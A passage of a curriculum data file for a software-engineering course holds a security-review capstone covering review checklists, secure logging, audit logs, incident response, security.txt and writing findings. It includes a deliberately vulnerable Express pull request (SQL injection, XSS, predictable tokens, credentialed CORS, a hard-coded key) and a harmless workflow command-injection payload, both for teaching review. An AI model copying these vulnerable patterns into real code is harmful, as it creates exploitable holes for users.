      'Apply the same audit to NearBrew\'s repositories (mobile app and API): dependency count, install scripts, audit triage and workflow review. Open one PR with the highest-value fix.',
      'Set up Renovate on a fork of this repo as an alternative to Dependabot (grouping, schedule, automerge for dev-dependency patches only after CI passes) and compare the PR noise.',
      'Create a deliberately vulnerable workflow in a throwaway repository (an `issues: opened` workflow that echoes the title in `run:`), open an issue with a harmless payload such as `"; echo INJECTED; echo "`, watch it execute in the logs, then fix it with `env:` and confirm.',
      'Run `npm ci --ignore-scripts` followed by `npm run build` in this repo and find out what breaks without the install scripts (hint: esbuild). Decide which CI jobs could safely skip scripts.',
    ],
    minutes: { learn: 30, practice: 60, explain: 30 },
    competencies: ['security', 'production-reliability', 'feature-ownership'],
    depth: 'detailed',
  },

  // ---------------------------------------------------------------------------
  // S8 — Security review and incident response (capstone)
  // ---------------------------------------------------------------------------
  {
    week: 8,
    module: 'security',
    slug: 'security-review-incident-response-capstone',
    title: 'Security review and incident response (capstone)',
    track: 'security',
    secondaryTracks: ['senior'],
    topics: [
      'security code review',
      'review checklist',
      'secure logging',
      'PII in logs',
      'audit logs',
      'detection',
      'incident response',
      'responsible disclosure',
      'security.txt',
      'RFC 9116',
      'writing security findings',
      'severity',
    ],
    objective:
      'By the end you can run a structured security review of a pull request or a whole small application, write findings that a teammate can reproduce and fix, and describe how you would detect, respond to and receive reports about a security issue.',
    whyItMatters:
      'Security work mostly succeeds or fails at review time and in the first hour of an incident. A senior engineer who spots the missing ownership check in a PR, writes a finding that gets fixed rather than argued about, keeps tokens out of the logs, and knows what to do when a researcher emails them is worth more than one who can recite the OWASP list. This capstone pulls the module together on two real targets: this repo, EngineerOS, and a deliberately vulnerable NearBrew pull request.',
    explanation: [
      'A security review is a **threat model applied to a diff** (S1). Before reading code line by line, ask what changed in terms of assets and trust boundaries: a new endpoint, a new field reaching the database, a new place user text is rendered, a new dependency, a new secret, a new outbound request, a change to rules, CORS, cookies or CI. Then go through a checklist so you do not rely on noticing things. The highest-yield item by far is **authorisation on every new entry point**: for each route, handler, resolver, queue consumer or security rule, who can call it, and is ownership or tenant checked on the server for every id taken from the request (S3, week 43)? IDOR and missing-auth bugs are common, high impact and easy to miss because the happy-path tests pass.',
      'The rest of the checklist follows the lessons of this module. **Input**: schema and size limits at the boundary, no mass assignment, parameterised queries, no server-side fetch of user URLs without the SSRF guard (S6). **Output**: user text rendered as text, with no `dangerouslySetInnerHTML`, `innerHTML` or template string HTML, and generic error responses (S4, S6). **Secrets**: nothing new in code, fixtures or logs, and the right kind of value in the right place (S5). **Dependencies**: who maintains the new package, is the name spelled right, does it add install scripts, and does the lockfile diff match the change (S7). **Abuse**: rate limits and cost bounds. **Tests**: at least one test for the deny path. Review the **tests that are missing** as carefully as the code that is present (week 35), and the configuration changes as carefully as the code (week 20).',
      '**Secure logging** is half detection and half liability. Logs must be useful enough to investigate an incident: who did what, to which object, when, from where, with what result, plus a request id that ties services together (week 23). They must never contain secrets or credentials (Authorization headers, cookies, session ids, API keys, passwords, reset tokens, full card numbers), and should minimise personal data (emails, precise locations, free-text notes), because logs are copied to many systems, kept for a long time and read by many people. Logging `req.headers` or a whole request body is the classic mistake. Use an allowlist of fields to log, redaction at the logger level as a safety net, and shorter retention for anything sensitive.',
      '**Audit logs** are different from debug logs: an append-only record of security-relevant actions (sign-in, failed sign-in, password and MFA changes, role changes, data exports, admin actions, API key creation, permission changes), stored so the actors they describe cannot edit them, and kept long enough to answer "who accessed tenant X\'s invoices last March?". In a multi-tenant SaaS, customers often ask for their own audit log. Good audit events have a stable schema (`actor`, `action`, `target`, `tenant`, `ip`, `userAgent`, `result`, `at`) and are written in the same transaction as the action, or via an outbox (week 41), so that they cannot silently go missing.',
      '**Detection and response** in a small team does not need a security operations centre. It needs a few alerts on signals that mean something (spikes in authorisation failures or 401s and 403s from one account or IP, many password resets, a burst of data exports, rules-denied writes in Firebase, an unusual cloud bill, a secret-scanning alert, a new admin account) and a rehearsed playbook. In order, the playbook is: **triage** (is it real, what is affected); **contain** (revoke keys and sessions, disable the feature flag, block the IP, tighten the rules); **eradicate and recover** (fix the bug, rotate secrets, restore data from backup); **communicate** (internally, to affected users, and to regulators where legally required, which can have strict deadlines under laws such as GDPR); and **learn**, with a blameless postmortem (week 39). Preserve evidence before cleaning up: export the relevant logs first.',
      '**Responsible disclosure** is how outsiders report issues to you. Publish a clear way to reach you, respond quickly and politely, do not threaten good-faith researchers, fix the issue, and credit them if they want credit. **RFC 9116** standardises `security.txt`: a text file at `/.well-known/security.txt` with at least a `Contact:` (an email address or URL) and an `Expires:` date, and optionally `Policy:`, `Acknowledgments:`, `Preferred-Languages:`, `Encryption:` and `Canonical:`. It costs five minutes, and it means a researcher who finds your open Firestore rules emails you rather than posting about it. For a GitHub repository, a `SECURITY.md` file plus GitHub\'s private vulnerability reporting plays the same role.',
      'A **finding** is a small persuasive document: if the reader cannot reproduce it or does not believe the impact, it will not be fixed. Use a consistent structure: a title that names the weakness and the asset; a severity with a one-line justification; the location; preconditions (what the attacker needs: nothing, an account, a specific role); impact, stated honestly, including limits; minimal reproduction steps someone else can follow; a recommendation, smallest safe fix first; and how to verify the fix. Calibrate severity on **likelihood multiplied by impact in this system\'s context**. Frameworks like CVSS help with consistency, but an unauthenticated read of a learner\'s own study notes is not the same severity as an unauthenticated read of customers\' addresses, even though the bug class is identical. Overstating severity burns trust as fast as missing bugs.',
      'Being honest also means reporting what is **not** a finding. If you check that EngineerOS\'s `RichText` component builds React elements from a fixed set of tokens and never uses `dangerouslySetInnerHTML`, and that its link regex only accepts `http(s)://` URLs (so a `javascript:` link cannot be created), write that down as a verified control. If you confirm that the Firebase web config is an identifier, not a secret, say so. A review that lists ten "critical" issues, half of them false positives, is less useful than one that lists five real ones and three verified non-issues.',
    ],
    examples: [
      {
        language: 'text',
        title: 'Security review checklist for a pull request',
        code: "Security review checklist for a pull request (use with the threat model from S1)\n\nAUTHZ        Every new route/handler/rule: who can call it? Is ownership/tenant checked on the\n             server for EVERY object id taken from the request? (S3, week 43 IDOR)\nAUTHN        Does it rely on the session/token, never a userId from the body or query?\nINPUT        Schema/allowlist validation at the boundary? Size limits? Unknown fields rejected?\n             Parameterised queries only? Any URL fetched server-side (SSRF)? Any file path built\n             from input?\nOUTPUT       Is user text rendered as text (no dangerouslySetInnerHTML / innerHTML / v-html)?\n             Are error messages generic? Any new CORS/CSP/cookie change? (S4)\nSECRETS      Any new key, token or password in code, config, tests, fixtures or logs?\n             Is it the right kind of value for where it is (public id vs secret)?\nLOGGING      Does it log tokens, Authorization headers, cookies, passwords, full request bodies,\n             emails or precise locations? Are security-relevant actions audit-logged?\nDEPS         New dependency? Who maintains it, how many transitive deps, any install scripts,\n             is the name spelled right, is the lockfile diff what you expect?\nABUSE        Can it be called in a loop? Rate limit per user and per IP? Expensive work bounded?\nTOKENS/IDS   Are new ids/tokens unguessable (crypto random, >= 128 bits) and expiring?\nFAILURE      Does it fail closed? What happens on timeout, partial failure, retry (idempotency)?\nTESTS        Is there a test proving the DENY path (other user, anonymous, other tenant)?",
      },
      {
        language: 'text',
        title: 'A finding written well (EngineerOS, rules overwrite)',
        code: "FINDING EOS-02: Unauthenticated clients can overwrite all synced progress\n\nSeverity:      High (for the owner of this deployment). Trivial to exploit with only the public\n               project id; impact is total loss of the learner's synced and, via sync, local progress.\nAsset:         integrity of engineeros/state (progress, notes, explanations)\nLocation:      firestore.rules, match /engineeros/state, `allow write`\nPreconditions: none beyond the project id, which ships in the public bundle\n\nDescription:   The write rule checks only that the document has the keys progress and savedAt\n               and that progress is a map. It does not check who is writing, the size or shape of\n               progress, or that savedAt is a timestamp.\n\nImpact:        Anyone can replace the document. Because the client applies a newer remote copy over\n               local state (ProgressContext.tsx, isNewer -> replaceState), a crafted document with a\n               far-future updatedAt can also overwrite the local copy on next load. Data is the\n               learner's own; no third-party PII. Deletes are denied (incidentally).\n\nReproduction:  1. In the Firestore emulator, load firestore.rules (lesson S5 lab).\n               2. As unauthenticatedContext(), setDoc engineeros/state with { progress: {}, savedAt: 1 }.\n               Expected: PERMISSION_DENIED.  Actual: success.\n\nRecommendation: Add Firebase Auth (Google sign-in); move data to users/{uid}/engineeros/state with\n               owner-only rules and shape/size validation (S5). Short term: export a backup.\nVerification:  Emulator tests: anonymous and other-user writes fail; owner writes of bad shape fail.\nStatus:        open",
      },
      {
        language: 'text',
        title: '/.well-known/security.txt (RFC 9116), placeholders for your own domain',
        code: "Contact: mailto:security@nearbrew.example\nExpires: 2027-10-01T00:00:00.000Z\nPreferred-Languages: en\nPolicy: https://nearbrew.example/security-policy\nCanonical: https://nearbrew.example/.well-known/security.txt",
      },
    ],
    keyTakeaways: [
      'Review the threat model of the diff first, then the checklist; authorisation on every new entry point is the highest-yield check.',
      'Logs need actor, action, target, result and request id, and must never contain tokens, cookies or passwords; minimise PII.',
      'Audit logs are append-only records of security-relevant actions, written reliably alongside the action.',
      'Incident response: triage, contain, eradicate and recover, communicate, learn; preserve evidence first.',
      'Publish security.txt (RFC 9116: Contact and Expires) or SECURITY.md so researchers can reach you.',
      'A good finding is reproducible, honestly scoped and calibrated to context; verified non-issues belong in the report too.',
    ],
    prerequisites: [
      'Lessons S1 to S7 of this module (especially S5 and S7, whose notes you reuse here)',
      'Week 20 (code review), week 23 (observability), week 39 (postmortems), week 43 (web security)',
    ],
    prerequisiteWeeks: [20, 23, 35, 39, 43],
    resources: [
      {
        title: 'RFC 9116: A File Format to Aid in Security Vulnerability Disclosure',
        url: 'https://www.rfc-editor.org/rfc/rfc9116',
        kind: 'docs',
        note: 'Read the field definitions (at least Contact, Expires, Policy and Canonical) and the section on where the file must be located.',
        minutes: 8,
      },
      {
        title: 'OWASP Logging Cheat Sheet',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html',
        kind: 'docs',
        note: 'Read "Which events to log" and "Data to exclude".',
        minutes: 8,
      },
      {
        title: 'Google SRE book: Managing Incidents',
        url: 'https://sre.google/sre-book/managing-incidents/',
        kind: 'book',
        note: 'Skim for roles (incident commander, communications) and the habit of a live incident document; the same structure works for security incidents.',
        minutes: 8,
        verify: true,
      },
      {
        title: 'OWASP Code Review Guide',
        url: 'https://owasp.org/www-project-code-review-guide/',
        kind: 'docs',
        note: 'Optional: skim the project page and the review checklist in the guide for items to add to your own checklist.',
        minutes: 4,
        verify: true,
      },
      {
        title: 'FIRST: Common Vulnerability Scoring System (CVSS)',
        url: 'https://www.first.org/cvss/',
        kind: 'docs',
        note: 'Optional: look at the base metrics (attack vector, privileges required, user interaction, impact) to calibrate severity consistently. Do not let the score replace context.',
        minutes: 4,
        verify: true,
      },
    ],
    exercise: {
      title: 'Capstone: security review of EngineerOS, then of a NearBrew pull request',
      scenario:
        'Part A: you are the security reviewer for EngineerOS (this repo) before its owner shares the URL more widely. It is a React SPA on GitHub Pages that keeps progress in localStorage and syncs it to one Firestore document with no sign-in. Part B: a teammate has opened NearBrew PR #218, "Share a check-in with friends", and asked for your review before Friday\'s release.',
      setup: [
        'Have this repo checked out, your S5 lab (Firestore emulator) and S7 audit notes at hand, and the findings template copied into a new file `security-review.txt`.',
        'Allow about 40 minutes for Part A and 20 for Part B.',
      ],
      steps: [
        'Part A, map the system: list the trust boundaries and assets. At minimum: the browser (localStorage), the GitHub Pages origin, Firestore `engineeros/state`, the CI pipeline, and third-party npm code in the bundle. Note who can reach each one.',
        'Walk the checklist over the repo, reading at least `firestore.rules`, `src/lib/firebase.ts`, `src/lib/sync.ts`, `src/state/ProgressContext.tsx`, `src/lib/storage.ts`, `src/lib/backup.ts`, `src/components/ui/RichText.tsx`, `index.html`, `firebase.json` and `.github/workflows/deploy.yml`.',
        'Verify, do not assume, the rendering of user and curriculum text: read `RichText.tsx` and confirm it only produces React elements (`code`, `strong`, `a`) and plain strings, never uses `dangerouslySetInnerHTML`, and that the link regex only matches `http(s)://` URLs. Run `grep -rln "dangerouslySetInnerHTML\\|innerHTML" src | grep -v src/data/curriculum` (lesson text mentions the words, so exclude it) and check that it prints nothing. Then find where your own explanation text is displayed (`ExplainStep.tsx`) and how. Record the result as a verified control.',
        'Using the S5 emulator lab, reproduce the open read and open overwrite of `engineeros/state` so your findings have real reproduction steps.',
        'Consider the browser side: what can any script running on the page origin read from localStorage? Note that a GitHub Pages project site lives at `https://<owner>.github.io/<repo>/`, and the origin is `https://<owner>.github.io`, shared by every project site of that account. Is there any CSP? (GitHub Pages cannot set response headers; check whether `index.html` has a CSP meta tag.)',
        'Write at least five findings in the template. The real issues you should find include: public read of the progress document; unauthenticated overwrite of it (with the sync impact); no authentication at all (and no App Check, so anyone can use the project\'s quota); localStorage readable by any script on the shared origin; CI build job holding write and OIDC permissions plus tag-pinned actions (from S7). Rate each one honestly: the data is the learner\'s own study notes and progress, not third-party PII.',
        'Add a "verified controls" section with at least three: for example, `RichText` cannot inject HTML; `validateProgress` rejects malformed remote and imported data; the Firebase web config is an identifier, not a secret; the catch-all rule denies other paths; the workflow uses no secrets and deploys with OIDC.',
        'Part B: review the NearBrew PR diff in the starter with the checklist. Write each issue as a short finding (title, severity, one-line fix). Aim for at least eight; the diff contains more than ten.',
        'Write the review comment you would actually post on PR #218: start with the blockers, group related issues, propose the fixed design (authenticated route, ownership check, random expiring token, allowlisted fields, parameterised queries, escaped output, no email or exact coordinates on the public page, redacted logging, no new dependency), and keep the tone collaborative.',
        'Finish by drafting a `security.txt` for NearBrew and a five-line incident playbook for "a stranger has overwritten my EngineerOS progress": what you do in the first 15 minutes.',
      ],
      starter: [
        { language: 'text', title: 'Findings template', code: "FINDING <ID>: <short title, stating the weakness and the asset>\n\nSeverity:     Critical | High | Medium | Low | Informational\n              (one line why: likelihood x impact, in THIS system's context)\nAsset:        what is at risk (data, money, availability, accounts)\nLocation:     file:line, route, rule, workflow step\nPreconditions: what the attacker needs (an account? the URL? nothing?)\n\nDescription:  2-4 sentences: what the weakness is and why it exists.\n\nImpact:       what an attacker can actually do, and to whom. Be concrete and honest\n              about limits (\"data is the owner's own study notes; no third-party PII\").\n\nReproduction: numbered, minimal, copy-pasteable steps that someone else can follow\n              1. ...\n              2. ...\n              Expected (secure) result: ...   Actual result: ...\n\nRecommendation: the fix, plus any defence in depth. Smallest safe change first.\nVerification:   how we will know it is fixed (the test that now fails closed).\nStatus:         open | accepted risk (who, until when) | fixed in <commit/PR>" },
        { language: 'diff', title: 'NearBrew PR #218: "Share a check-in with friends" (deliberately vulnerable)', code: "PR #218  \"Share a check-in with friends\"  (NearBrew API, Express + Postgres)\n\ndiff --git a/package.json b/package.json\n@@ \"dependencies\": {\n     \"express\": \"^4.21.0\",\n+    \"expres-rate-limiter\": \"^0.1.3\",\n     \"pg\": \"^8.13.0\",\n\ndiff --git a/src/routes/share.js b/src/routes/share.js\nnew file mode 100644\n+const express = require('express');\n+const { pool } = require('../db');\n+const router = express.Router();\n+\n+const SHARE_SECRET = 'nbk_live_6f1c0d2a9e7b4c3f8a5d';   // TODO move to env\n+\n+// POST /api/checkins/:id/share   body: { note, expiresInDays, ...options }\n+router.post('/api/checkins/:id/share', async (req, res) => {\n+  console.log('share request', req.headers, req.body);\n+  try {\n+    const checkin = await pool.query(\n+      `SELECT * FROM checkins WHERE id = ${req.params.id}`\n+    );\n+    if (!checkin.rows.length) return res.status(404).json({ error: 'no such checkin' });\n+\n+    const token = Buffer.from(String(checkin.rows[0].id)).toString('base64');\n+    const share = { checkin_id: req.params.id, token, ...req.body };\n+    const cols = Object.keys(share).join(', ');\n+    const vals = Object.values(share);\n+    await pool.query(\n+      `INSERT INTO shares (${cols}) VALUES (${vals.map((_, i) => '$' + (i + 1)).join(', ')})`,\n+      vals\n+    );\n+    res.json({ url: `https://nearbrew.app/s/${token}` });\n+  } catch (err) {\n+    res.status(500).json({ error: err.message, stack: err.stack });\n+  }\n+});\n+\n+// GET /s/:token  public share page\n+router.get('/s/:token', async (req, res) => {\n+  const { rows } = await pool.query(\n+    `SELECT s.note, c.cafe_name, c.lat, c.lng, u.email, u.display_name\n+       FROM shares s JOIN checkins c ON c.id = s.checkin_id JOIN users u ON u.id = c.user_id\n+      WHERE s.token = $1`,\n+    [req.params.token]\n+  );\n+  if (!rows.length) return res.status(404).send('Not found');\n+  const r = rows[0];\n+  res.set('Access-Control-Allow-Origin', req.headers.origin || '*');\n+  res.set('Access-Control-Allow-Credentials', 'true');\n+  res.send(`<h1>${r.display_name} checked in at ${r.cafe_name}</h1>\n+    <p>${r.note}</p>\n+    <p>Contact: ${r.email}</p>\n+    <img src=\"https://maps.example/static?center=${r.lat},${r.lng}&zoom=18\">`);\n+});\n+\n+module.exports = router;\n\ndiff --git a/src/app.js b/src/app.js\n+app.use(require('./routes/share'));          // mounted before requireAuth middleware\n app.use(requireAuth);" },
      ],
      expected: [
        'Part A: five or more findings, each with real reproduction steps, honest severity, and a fix. Typical ratings: open overwrite High, open read Medium (own notes, but readable by anyone who can see the bundle), no auth or App Check Medium (it is the root cause), localStorage on a shared github.io origin Low, CI permissions and unpinned actions Low to Medium.',
        'A verified-controls section confirming `RichText` never uses `dangerouslySetInnerHTML` and only links `http(s)` URLs, and that the grep finds no `innerHTML` use in app code.',
        'Part B: findings including missing authentication (route mounted before `requireAuth`), no ownership check (IDOR: anyone can share anyone\'s check-in), SQL injection via `req.params.id`, SQL injection and mass assignment via `...req.body` keys used as column names, a predictable token (base64 of the id), ignored expiry, hard-coded secret, logging of all headers (cookies and Authorization) and the body, stack traces returned to clients, stored XSS in `note` and `display_name`, exposure of email and exact coordinates on a public page, reflected-origin CORS with credentials, and a likely typosquatted dependency (`expres-rate-limiter`) that is not even used.',
        'A review comment that a teammate could act on without a meeting.',
      ],
      hints: [
        'For each new route in the diff, ask the authorisation questions first: who can call it, and is ownership checked? Two of the most severe issues fall out immediately.',
        'Template strings building SQL or HTML are the tell for injection and XSS respectively; check every `${...}` in the diff.',
        'For EngineerOS severity, ask "who is harmed and how badly?" A wiped study log is a real loss to its owner but is not a breach of other people\'s data. Say so in the impact section.',
        'For the shared-origin point, remember that localStorage is per origin (scheme, host and port), not per path.',
      ],
      verification: [
        'Every finding has a reproduction someone else could follow, and at least the two Firestore findings were reproduced in the emulator.',
        'Your severities are justified in one line each and you could defend them to a sceptical reviewer.',
        'You listed at least three verified controls, including the `RichText` check you actually performed.',
        'Your PR #218 review identifies the authentication, IDOR, SQL injection, XSS and logging issues as blockers.',
      ],
    },
    successChecklist: [
      'I produced at least five reproducible, honestly rated findings for EngineerOS using the template.',
      'I verified by reading the code that `RichText` never uses `dangerouslySetInnerHTML`, and recorded it as a control.',
      'I found at least eight issues in the NearBrew PR and wrote a review comment with a fixed design.',
      'I can list what must never be logged and what an audit log entry contains.',
      'I drafted a valid `security.txt` with Contact and Expires.',
      'I can describe the incident steps in order: triage, contain, eradicate and recover, communicate, learn.',
    ],
    questions: [
      {
        question:
          'In the NearBrew PR, the developer argues: "the share token is long and random-looking, and you need the link to see the page, so it is fine that `/s/:token` is public." Evaluate that.',
        answer:
          'A public capability URL can be a fine design, but only if the token is actually unguessable and the page shows only what you intend to share. Here the token is `base64(checkinId)`, which is trivially reversible and enumerable: anyone can base64 sequential ids and walk every share. The token needs at least 128 bits from a CSPRNG (`crypto.randomBytes(16)` or more), stored hashed, with an enforced expiry and a way to revoke it. Even with a good token, the page exposes the user\'s email and exact coordinates, which a share of "I checked in at Blue Door" does not need, and it renders `note` and `display_name` as raw HTML, giving stored XSS on a public page. And creating a share must require authentication and ownership, otherwise anyone can mint links for other people\'s check-ins.',
      },
      {
        question:
          'Rate the severity of "EngineerOS progress document is publicly readable" and justify it. How would the rating change if the same rule protected NearBrew users\' saved home locations?',
        answer:
          'For EngineerOS I would rate it Medium. Exploitation is trivial and needs no authentication, since the project id is in the public bundle, but the data is the owner\'s own learning progress and notes, there is a single user, and nobody else\'s personal data is exposed, so the impact is limited to the owner\'s privacy, which still matters if they write candid reflections about work. The same rule protecting NearBrew users\' home locations would be Critical: trivial exploitation combined with exposure of many people\'s sensitive personal data, physical-safety implications, and likely legal notification duties. The bug class is identical; the severity comes from the assets and the people affected, which is why findings must state impact in context rather than by category.',
      },
      {
        question:
          'Your on-call phone shows a GitHub secret-scanning alert: a NearBrew Stripe secret key was pushed to a public branch 20 minutes ago. Walk through the first hour.',
        answer:
          'Triage and contain first: confirm it is a live secret key, not a test or publishable one, then roll it in Stripe immediately and deploy the replacement from the secret manager, accepting a brief payment blip if necessary, because a public key must be assumed stolen. Preserve evidence: save the alert, the commit and push details, and export Stripe request logs and events for the exposure window before anything rotates out. Investigate: look in those logs for API calls, refunds, payouts or customer data access you do not recognise, and identify how the key got into the repository. Communicate: open an incident channel and live document, assign an incident commander, and inform whoever owns payments and legal if there is any sign of misuse. Then follow up: prevention such as push protection, a pre-commit scanner and moving the key out of any local files, optional history cleanup, and a blameless postmortem.',
      },
    ],
    explainPrompt:
      'You have finished the EngineerOS security review. Explain your top findings and recommendations to the app\'s owner, a busy senior engineer, in a way that is honest about real impact, distinguishes real issues from non-issues, and ends with a prioritised plan.',
    rubric: [
      'Leads with the most important issue (unauthenticated write, then read) and explains impact in context, without exaggeration.',
      'Includes at least one verified non-issue (for example RichText, the public apiKey) and how it was verified.',
      'Recommendations are concrete and ordered: what to do this week vs later.',
      'Mentions detection or recovery (backups, monitoring rules denials) and a way for others to report issues.',
      'Plain language; a busy reader could act on it in five minutes.',
    ],
    referenceExplanation:
      "The headline: anyone who opens the site can read and overwrite your synced progress. The Firebase project id ships in the bundle, which is fine by itself, and the Firestore rules allow unauthenticated reads of `engineeros/state` and any write that has the keys `progress` and `savedAt`. I reproduced both in the emulator. The overwrite matters most. Sync treats a newer remote copy as the truth, so a crafted document could wipe your local copy as well. I rated that High for you. The read is Medium: it's your own notes, not other people's data, but your explanations might be candid. The root cause is that there's no authentication, and without App Check anyone can also spend your project's quota. Lower down: the GitHub Pages origin is shared by every project site on your account, so any script on any of them can read this app's localStorage. And the CI build job holds Pages-write and OIDC permissions it doesn't need, with actions pinned to tags rather than SHAs. A few things I checked are fine. `RichText` only builds React elements from a fixed set of tokens, never uses `dangerouslySetInnerHTML`, and only links http(s) URLs. `validateProgress` rejects malformed remote and imported data. The apiKey isn't a secret, so don't rotate it. My plan: today, export a backup. This week, add Google sign-in, move the data to `users/{uid}`, and deploy owner-only rules with shape and size checks, with the emulator tests from the lab in CI. Next, move write permissions onto the deploy job and pin actions to SHAs with Dependabot. Then add a SECURITY.md so anyone who finds something can reach you.",
    stretch: {
      title: 'Fix what you found, and prove it',
      description:
        'Turn your top EngineerOS findings into pull requests on your fork: Google sign-in plus owner-only rules (the S5 stretch), the hardened workflow and dependabot.yml (S7), and a `SECURITY.md`. For each PR, include the finding ID, a test that fails before and passes after (emulator rules tests, or a workflow lint), and update each finding\'s Status line. For Part B, rewrite PR #218 properly as a small Express app with Postgres in Docker, and add tests that an anonymous user, another user and a forged token are all denied.',
    },
    lightTask:
      'In 30 minutes: read `firestore.rules`, `src/components/ui/RichText.tsx` and `.github/workflows/deploy.yml`, then write three findings for EngineerOS in the template (public read, unauthenticated overwrite, CI permissions) and one verified control (RichText never uses `dangerouslySetInnerHTML`), with honest severities.',
    intensiveExtras: [
      'Do Part B as a pair exercise: swap the PR diff with a colleague or a friend, review independently, then compare findings and severities and discuss every disagreement.',
      'Write a structured logger wrapper for NearBrew\'s API that only logs an allowlist of fields and redacts `authorization`, `cookie`, `password`, `token` and email-like values, with unit tests.',
      'Design the audit-log table for a multi-tenant invoicing SaaS (columns, indexes, retention, who can read it, how it is written transactionally) and write the query a customer admin would use to see "who exported invoices last month".',
      'Run a 30-minute tabletop exercise on your own: "NearBrew\'s Firestore rules were deployed with `allow read: if true` for 6 hours." Write the timeline, containment steps, how you would find out what was read (and what you cannot know), and the user communication.',
    ],
    minutes: { learn: 30, practice: 60, explain: 30 },
    competencies: ['security', 'technical-communication', 'feature-ownership'],
    depth: 'detailed',
  },
];
